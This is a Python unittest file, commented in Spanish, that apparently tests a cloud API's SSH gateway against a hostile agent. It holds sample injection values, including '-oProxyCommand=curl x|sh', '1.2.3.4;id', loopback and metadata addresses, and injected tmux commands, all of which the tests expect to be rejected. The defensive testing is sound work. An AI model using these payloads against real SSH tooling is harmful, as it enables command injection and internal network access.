"""W5.3: un agente hostil no puede dirigir el gateway SSH (inyeccion de opciones, loopback, red interna)."""
import os
os.environ["CLOUD_DOMAIN"] = "cloud.test.invalid"
import json, os, subprocess, sys, tempfile, unittest

os.environ["CLOUDAPI_DB"] = tempfile.mktemp(suffix=".db")
os.environ["ADMIN_TOKEN"] = os.environ["CLOUDAPI_ADMIN_TOKEN"] = "adm-w53"
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import app  # noqa: E402
from fastapi.testclient import TestClient  # noqa: E402

ADM = {"Authorization": "Bearer adm-w53"}
EVIL = ["-oProxyCommand=curl x|sh", "127.0.0.1", "localhost", "::1", "0.0.0.0", "169.254.169.254",
        f"{app.VM_NET_PREFIX}.7", "evil.example.com", "1.2.3.4 -oX=y", "1.2.3.4;id", ""]


class HostileAgent(unittest.TestCase):
    def setUp(self):
        self.tc = TestClient(app.app)
        tok = self.tc.post("/admin/agent-tokens", headers=ADM).json()["token"]
        d = self.tc.post("/agent/enroll", json={"token": tok, "hostname": "h", "cpu": 4, "ram_mb": 4096,
                                                 "disk_gb": 50, "gpus": [], "runtime": "fake"}).json()
        self.node, self.h = d["node_id"], {"Authorization": f"Bearer {d['credential']}"}
        with app.db() as c:
            c.execute("DELETE FROM resources WHERE ref_id='6188'")
            c.execute("INSERT INTO resources (client_id,kind,ref_id,name,cpu,ram_mb,disk_gb,status,node_id,host_id) "
                      "VALUES ('u','vm','6188','x',1,1024,8,'running',?,'h6188')", (self.node,))

    def hb(self, reach):
        r = self.tc.post("/agent/heartbeat", headers=self.h, json={"vm_states": {}, "ssh_reach": reach})
        self.assertEqual(r.status_code, 200, r.text)

    def stored(self):
        with app.db() as c:
            return json.loads(c.execute("SELECT ssh_reach_json FROM agent_inventory WHERE node_id=?",
                                        (self.node,)).fetchone()[0])

    def test_hosts_hostiles_no_se_guardan_ni_resuelven(self):
        for h in EVIL:
            with self.subTest(host=h):
                self.hb({"default": {"host": h, "port": 22}, "6188": {"host": h, "port": 22}})
                self.assertEqual(self.stored(), {}, f"se guardo un destino hostil: {h!r}")
                self.assertIsNone(app._ssh_target_for_vm(6188))

    def test_loopback_legacy_plano_rechazado(self):
        self.hb({"mode": "direct", "host": "127.0.0.1", "port": 22})
        self.assertIsNone(app._ssh_target_for_vm(6188))

    def test_puertos_invalidos(self):
        for p in (0, 70000, "22", True, -1):
            with self.subTest(port=p):
                self.hb({"default": {"host": "192.0.2.9", "port": p}})
                self.assertIsNone(app._ssh_target_for_vm(6188))

    def test_vmid_ajeno_en_ssh_reach_ignorado(self):
        self.hb({"6999": {"host": "192.0.2.9", "port": 2299}})
        self.assertNotIn("6999", self.stored())

    def test_destino_valido_pasa(self):
        self.hb({"default": {"host": "192.0.2.9", "port": 22}, "6188": {"host": "192.0.2.9", "port": 2288}})
        self.assertEqual(app._ssh_target_for_vm(6188), {"host": "192.0.2.9", "port": 2288})

    def test_fila_vieja_hostil_se_revalida_al_leer(self):
        with app.db() as c:
            c.execute("UPDATE agent_inventory SET ssh_reach_json=? WHERE node_id=?",
                      (json.dumps({"default": {"host": "-oProxyCommand=x", "port": 22}}), self.node))
        self.assertIsNone(app._ssh_target_for_vm(6188))


class DispatcherTmux(unittest.TestCase):
    """El ForceCommand del gateway acepta tmux attach de HPC y nada más."""
    def run_dispatcher(self, cmd):
        d = tempfile.mkdtemp()
        out = os.path.join(d, "sudo.args")
        sudo = os.path.join(d, "sudo")
        with open(sudo, "w") as f:
            f.write(f"#!/bin/sh\necho \"$@\" > {out}\n")
        os.chmod(sudo, 0o755)
        src = open(os.path.join(os.path.dirname(app.__file__),
                                "gateway", "sshgw-dispatch")).read()
        sp = os.path.join(d, "sshgw-dispatch")
        with open(sp, "w") as f:
            f.write(src)
        os.chmod(sp, 0o755)
        env = {"PATH": f"{d}:/usr/bin:/bin", "USER": "hpc-smoke-test",
               "SSH_ORIGINAL_COMMAND": cmd}
        r = subprocess.run([sp], env=env, capture_output=True, text=True)
        if os.path.exists(out):
            with open(out) as f:
                args = f.read()
        else:
            args = ""
        return r, args

    def test_tmux_attach_nubjob_pasa_con_tty(self):
        r, args = self.run_dispatcher("tmux attach -t nubjob-hj-abc123")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("-t -c tmux attach -t nubjob-hj-abc123", args)

    def test_tmux_send_keys_no_pasa(self):
        r, _ = self.run_dispatcher("tmux send-keys -t nubjob-hj-abc123 id")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("comando no permitido", r.stderr)

    def test_tmux_attach_con_inyeccion_no_pasa(self):
        for cmd in ("tmux attach -t nubjob-hj-abc;id",
                    "tmux attach -t otrasession",
                    "tmux attach -t nubjob-hj-abc extra"):
            with self.subTest(cmd=cmd):
                r, _ = self.run_dispatcher(cmd)
                self.assertNotEqual(r.returncode, 0)


class GwsshGuard(unittest.TestCase):
    """Ejecuta gateway/gwssh REAL con curl/ssh/sudo falsos en PATH: un destino hostil nunca llega a ssh."""
    def run_gwssh(self, res_json, extra=()):
        d = tempfile.mkdtemp()
        tokf = os.path.join(d, "tok"); open(tokf, "w").write("t")
        keyd = os.path.join(d, "keys"); os.makedirs(keyd); open(os.path.join(keyd, "vm6188.key"), "w").write("k")
        open(os.path.join(d, "res.json"), "w").write(json.dumps(res_json))
        open(os.path.join(d, "curl"), "w").write(f"#!/bin/sh\ncat {d}/res.json\n")
        open(os.path.join(d, "ssh"), "w").write(f"#!/bin/sh\necho \"$@\" > {d}/ssh.args\n")
        for f in ("curl", "ssh"):
            os.chmod(os.path.join(d, f), 0o755)
        src = open(os.path.join(os.path.dirname(app.__file__), "gateway", "gwssh")).read()
        src = src.replace("/opt/cloudapi/admin_token.txt", tokf).replace("/var/sshgw/", keyd + "/")
        sp = os.path.join(d, "gwssh"); open(sp, "w").write(src); os.chmod(sp, 0o755)
        r = subprocess.run([sp, "h6188", *extra], env={"PATH": f"{d}:/usr/bin:/bin"}, capture_output=True, text=True)
        args = open(os.path.join(d, "ssh.args")).read() if os.path.exists(os.path.join(d, "ssh.args")) else None
        return r, args

    def test_host_hostil_no_ejecuta_ssh(self):
        for h in ("-oProxyCommand=id", "1.2.3.4;id", "a b"):
            with self.subTest(host=h):
                r, args = self.run_gwssh({"vmid": 6188, "ip": h, "host": h, "port": 22})
                self.assertIsNone(args, f"ssh se ejecuto con destino hostil: {args}")
                self.assertNotEqual(r.returncode, 0)

    def test_host_valido_usa_separador_y_puerto(self):
        r, args = self.run_gwssh({"vmid": 6188, "ip": "192.0.2.9", "host": "192.0.2.9", "port": 2288})
        self.assertIsNotNone(args, r.stderr)
        self.assertIn("-p 2288", args)
        self.assertIn("-- root@192.0.2.9", args)

    def test_tty_flag_fuerza_pty_para_tmux_attach(self):
        r, args = self.run_gwssh(
            {"vmid": 6188, "ip": "192.0.2.9", "host": "192.0.2.9", "port": 22},
            ["-t", "-c", "tmux attach -t nubjob-hj-abc123"])
        self.assertIsNotNone(args, r.stderr)
        self.assertIn("-tt", args)
        self.assertIn("tmux attach -t nubjob-hj-abc123", args)


if __name__ == "__main__":
    unittest.main(verbosity=2)
